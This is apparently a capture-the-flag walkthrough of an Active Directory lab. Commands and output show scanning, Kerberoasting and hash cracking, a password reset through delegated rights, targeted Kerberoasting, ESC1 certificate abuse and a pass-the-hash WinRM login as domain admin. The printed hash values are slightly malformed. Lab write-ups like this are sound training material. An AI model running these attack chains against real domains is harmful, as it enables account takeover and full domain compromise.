+++
title = "Arasaka - Walkthrough"
date = "2026-12-03"
author = "nvru"
description = "Walkthrough for the Arasaka lab (Easy Windows / Active Directory)."
tags = [
  "ctf",
  "walkthrough",
  "windows",
  "active-directory",
  "smb",
  "ldap",
  "bloodhound",
  "kerberoasting",
  "bloodyad",
  "genericwrite",
  "targeted-kerberoasting",
  "adcs",
  "esc1",
  "certipy",
  "evil-winrm",
  "privilege-escalation",
  "easy"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Windows Server
- **Difficulty:** `Easy`
- **Attacker IP:** `10.200.129.62`
- **Target Machine:** `10.1.165.162`
- **Hostname:** `DC01.hacksmarter.local`
- **Domain:** `hacksmarter.local`
- **Initial Credentials:** `faraday:hacksmarter123`

The objective was to perform an internal penetration test against the client's Active Directory Domain Controller, identify security weaknesses, and assess whether privileges could be escalated from a standard domain user to Domain Administrator.

---

## Port Scanning

### RustScan

```bash
rustscan -a 10.1.165.162 -b 500 -- -Pn -sC -sV -A -oN nmap/init
```

### Results

```text
PORT      STATE SERVICE          VERSION
53/tcp    open  domain           DNS
88/tcp    open  kerberos-sec     Microsoft Windows Kerberos
135/tcp   open  msrpc            Microsoft Windows RPC
139/tcp   open  netbios-ssn      Microsoft Windows NetBIOS
389/tcp   open  ldap             Microsoft Active Directory LDAP
445/tcp   open  microsoft-ds     SMB
464/tcp   open  kpasswd5         Kerberos Password Service
593/tcp   open  ncacn_http       Microsoft Windows RPC over HTTP
636/tcp   open  ssl/ldap         Microsoft Active Directory LDAPS
3268/tcp  open  ldap             Active Directory Global Catalog
3269/tcp  open  ssl/ldap         Active Directory Global Catalog SSL
3389/tcp  open  ms-wbt-server    Remote Desktop Protocol
5985/tcp  open  http             Microsoft HTTPAPI 2.0
9389/tcp  open  mc-nmf           .NET Message Framing
49664/tcp open  msrpc            Microsoft Windows RPC
49669/tcp open  msrpc            Microsoft Windows RPC
52759/tcp open  ncacn_http       Microsoft Windows RPC over HTTP
52760/tcp open  msrpc            Microsoft Windows RPC
52772/tcp open  msrpc            Microsoft Windows RPC
52788/tcp open  msrpc            Microsoft Windows RPC
52802/tcp open  msrpc            Microsoft Windows RPC
52820/tcp open  msrpc            Microsoft Windows RPC
```

Additional findings:

- **Hostname:** `DC01`
- **Domain:** `hacksmarter.local`
- **FQDN:** `DC01.hacksmarter.local`
- **OS:** Windows Server
- **Certificate Authority:** `hacksmarter-DC01-CA`
- **SMB signing:** Enabled and required
- **Clock skew:** Approximately `-2` seconds
- **RDP:** Port `3389` open
- **WinRM:** Port `5985` open
- **LDAP / LDAPS:** Ports `389` and `636` open

The scan identified a Windows Active Directory Domain Controller exposing standard AD services. The presence of a Certificate Authority suggested that Active Directory Certificate Services may also be deployed.

---

## Enumeration

### SMB & LDAP

I first checked for null and guest access, but neither was enabled.

```bash
nxc smb 10.1.165.162 -u '' -p ''
nxc smb 10.1.165.162 -u '' -p '' --shares
nxc smb 10.1.165.162 -u 'guest' -p ''
```

![Guest SMB check](/images/hsm/arasaka/01.png)

I then tested the provided credentials. They worked, confirming valid domain access as `faraday`.

```bash
nxc smb 10.1.165.162 -u 'faraday' -p 'hacksmarter123'
nxc smb 10.1.165.162 -u 'faraday' -p 'hacksmarter123' --shares
```

![Faraday SMB access](/images/hsm/arasaka/02.png)

LDAP authentication also worked.

```bash
nxc ldap hacksmarter.local -u 'faraday' -p 'hacksmarter123'
```

![LDAP authentication](/images/hsm/arasaka/03.png)

---

### BloodHound

With valid credentials, I collected BloodHound data.

```bash
bloodhound-ce-python -u 'faraday' -p 'hacksmarter123' -d hacksmarter.local \
  -dc DC01.hacksmarter.local -ns 10.1.165.162 -c all --zip
```

![BloodHound collection](/images/hsm/arasaka/04.png)

Faraday did not have interesting outbound permissions.

![Faraday permissions](/images/hsm/arasaka/05.png)

Looking at Domain Admins, I found that `THE_EMPEROR` was a member of the group.

![Domain Admins](/images/hsm/arasaka/06.png)

I also identified Kerberoastable users, including `alt.svc` and `yorinobu`.

![Kerberoastable users](/images/hsm/arasaka/07.png)

---

## Privilege Escalation

### faraday → alt.svc

I performed Kerberoasting against the domain and obtained a hash for `alt.svc`.

```bash
nxc ldap hacksmarter.local -u faraday -p hacksmarter123 --kerberoasting output.txt
```

![Kerberoasting](/images/hsm/arasaka/08.png)

I cracked the hash with Hashcat and rockyou.

```bash
hashcat -m 13100 -a 0 output.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt
```

The recovered password was:

```text
babygirl1
```

![Cracked hash](/images/hsm/arasaka/09.png)

I validated the credentials over SMB.

```bash
nxc smb 10.1.165.162 -u 'alt.svc' -p 'babygirl1' --shares
```

![alt.svc SMB access](/images/hsm/arasaka/10.png)

---

### alt.svc → yorinobu

BloodHound showed a path from `alt.svc` to `yorinobu`. I used bloodyAD to reset `yorinobu`'s password.

```bash
bloodyAD --host DC01.hacksmarter.local -d hacksmarter.local \
  -u 'alt.svc' -p 'babygirl1' set password 'yorinobu' 'Password123!'
```

![Password reset](/images/hsm/arasaka/11.png)

I confirmed the new password worked.

```bash
nxc smb 10.1.165.162 -u 'yorinobu' -p 'Password123!' --shares
```

![yorinobu SMB access](/images/hsm/arasaka/12.png)

BloodHound also showed that `yorinobu` was a member of Remote Desktop Users.

![Remote Desktop Users](/images/hsm/arasaka/13.png)

---

### yorinobu → soulkiller.svc

BloodHound revealed that `yorinobu` had `GenericWrite` over `SOULKILLER.SVC`.

![GenericWrite over soulkiller.svc](/images/hsm/arasaka/14.png)

This permission can be abused for targeted Kerberoasting by setting an SPN on the target account and requesting a service ticket. I used `targetedKerberoast` to automate the attack.

```bash
git clone https://github.com/ShutdownRepo/targetedKerberoast.git
cd targetedKerberoast/
python -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
```

```bash
python targetedKerberoast.py -v -d "hacksmarter.local" \
  -u "yorinobu" -p "Password123!" -o Kerberoastables.txt
```

![Targeted Kerberoast](/images/hsm/arasaka/15.png)

The output contained hashes for both `alt.svc` and `soulkiller.svc`.

![Kerberoastable hashes](/images/hsm/arasaka/16.png)

I cracked the `soulkiller.svc` hash with Hashcat.

```bash
hashcat -m 13100 -a 0 Kerberoastables.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt
```

The recovered password was:

```text
MYPassword123#
```

![Cracked soulkiller hash](/images/hsm/arasaka/17.png)

I validated the credentials.

```bash
nxc ldap hacksmarter.local -u 'soulkiller.svc' -p 'MYPassword123#'
```

![soulkiller.svc LDAP access](/images/hsm/arasaka/18.png)

---

### soulkiller.svc → THE_EMPEROR (ESC1)

After checking SMB and BloodHound with `soulkiller.svc`, I looked for vulnerable AD CS templates.

```bash
certipy find -u 'soulkiller.svc' -p 'MYPassword123#' -dc-ip 10.1.165.162 \
  -target DC01.hacksmarter.local -vulnerable
```

Certipy identified the `AI_Takeover` template as vulnerable to **ESC1**.

![ESC1 vulnerable template](/images/hsm/arasaka/19.png)

ESC1 allows a low-privileged user to request a certificate that specifies an arbitrary identity and then authenticate as that account. I requested a certificate impersonating `THE_EMPEROR@hacksmarter.local`.

```bash
certipy req -username soulkiller.svc -password 'MYPassword123#' \
  -ca hacksmarter-DC01-CA -target DC01.hacksmarter.local \
  -template AI_Takeover -upn THE_EMPEROR@hacksmarter.local -dc-ip 10.1.165.162
```

An initial attempt failed due to DNS resolution, but specifying the DC IP resolved the issue.

![Failed certificate request](/images/hsm/arasaka/20.png)

Certipy successfully issued the certificate and saved it as `the_emperor_10.pfx`.

![Certificate issued](/images/hsm/arasaka/21.png)

I authenticated with the PFX to retrieve `THE_EMPEROR`'s NT hash.

```bash
certipy auth -pfx the_emperor_10.pfx -dc-ip 10.1.165.162
```

![Certipy auth](/images/hsm/arasaka/22.png)

The recovered hash was:

```text
aad3b435b51404eeaad3b435b51404eee:d87640dbd083dc7f90f5f30bd6789b133
```

Finally, I authenticated over WinRM as `THE_EMPEROR`.

```bash
evil-winrm-py -i hacksmarter.local -u the_emperor -H d87640dbd083dc7f90f5f30bd6789b133
```

![THE_EMPEROR WinRM shell](/images/hsm/arasaka/23.png)

This confirmed Domain Administrator access.

---

## Tools

### Enumeration

```bash
pipx install git+https://github.com/Pennyw0rth/NetExec
pipx install bloodhound-ce
```

### Privilege Escalation / Access

```bash
pipx install bloodyAD
pipx install certipy-ad
pipx install evil-winrm-py
```

### Targeted Kerberoasting

```bash
git clone https://github.com/ShutdownRepo/targetedKerberoast.git
cd targetedKerberoast/
python -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
```

---

## Credentials

```text
faraday:hacksmarter123
alt.svc:babygirl1
yorinobu:Password123!
soulkiller.svc:MYPassword123#
THE_EMPEROR:aad3b435b51404eeaad3b435b51404eee:d87640dbd083dc7f90f5f30bd6789b133
```

## Flags

```text
root:fcf1dd0f08d1068a2f151fd2ec5ecf05
```
